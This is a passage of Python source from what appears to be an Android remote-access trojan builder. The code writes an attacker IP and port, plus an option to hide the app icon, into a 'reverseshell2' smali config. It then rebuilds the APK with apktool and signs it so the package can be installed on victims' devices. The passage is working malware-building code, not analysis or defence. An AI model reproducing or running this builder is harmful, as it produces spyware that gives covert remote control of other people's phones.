            ["git", "log", "--oneline", "-1"],
            cwd=os.path.dirname(os.path.abspath(__file__)) or ".",
            stderr=subprocess.DEVNULL).decode("utf-8", "replace").strip()
    except Exception:
        head = "(not a git checkout)"
    print(stdOutput("info") + "Building from source snapshot: %s" % head)
    print(stdOutput("info") + "If that is NOT today's fix commit: stop, run 'git pull', rebuild.")

    log = get_log()
    log.info("build", "building APK for %s:%s -> %s" % (ip, port, output or "karma.apk"))
    editor = os.path.join("Compiled_apk", "smali", "com", "example", "reverseshell2", "config.smali")
    try:
        with open(editor, "r") as fh:
            original = fh.read()
        patched = patch_config_smali(original, ip, str(port), bool(icon))
    except (OSError, ValueError) as e:
        print(stdOutput("error") + str(e))
        log.exception("build", e)
        sys.exit(1)

    java = _find_java()
    if not java:
        print(stdOutput("error") + "Java not installed or found. Install Temurin 8 "
              "(Windows: winget install EclipseAdoptium.Temurin.8.JDK)")
        sys.exit(1)
    java_version = execute([java, "-version"])
    if java_version.returncode:
        print(stdOutput("error") + "Java found at %s but 'java -version' failed" % java)
        sys.exit(1)

    try:
        with open(editor, "w") as fh:
            fh.write(patched)
        print(stdOutput("info") + "\033[0mGenerating APK  (\033[1m%s:%s\033[0m)" % (ip, port))
        que = queue.Queue()
        t = threading.Thread(target=executeCMD,
                             args=[[java, "-jar", os.path.join("Jar_utils", "apktool.jar"),
                                    "b", "Compiled_apk", "-o", outFileName], que])
        t.start()
        while t.is_alive():
            animate("Building APK ")
        t.join()
        print(" ")
        resOut = que.get()
        if resOut.returncode:
            print("\r" + (resOut.stderr or resOut.stdout or "build failed"))
            print(stdOutput("error") + "Building Failed")
            log.error("build", "apktool build failed", (resOut.stderr or resOut.stdout or "")[:1000])
            return False
        print(stdOutput("success") + "Successfully apk built in \033[1m\033[32m" + getpwd(outFileName) + "\033[0m")
        print(stdOutput("info") + "\033[0mSigning the apk")
        t = threading.Thread(target=executeCMD,
                             args=[[java, "-jar", os.path.join("Jar_utils", "sign.jar"),
                                    "-a", outFileName, "--overwrite"], que])
        t.start()
        while t.is_alive():
            animate("Signing Apk ")
        t.join()
        print(" ")
        resOut = que.get()
        if resOut.returncode:
            print("\r" + (resOut.stderr or resOut.stdout or "signing failed"))
            print(stdOutput("error") + "Signing Failed")
            log.error("build", "APK signing failed", (resOut.stderr or resOut.stdout or "")[:1000])
            return False
        print(stdOutput("success") + "Successfully signed the apk \033[1m\033[32m" + outFileName + "\033[0m")
        log.info("build", "APK built and signed: " + outFileName)
        return True
    finally:
        # never leave the tracked smali tree dirty, whatever happened above
        with open(editor, "w") as fh:
            fh.write(original)
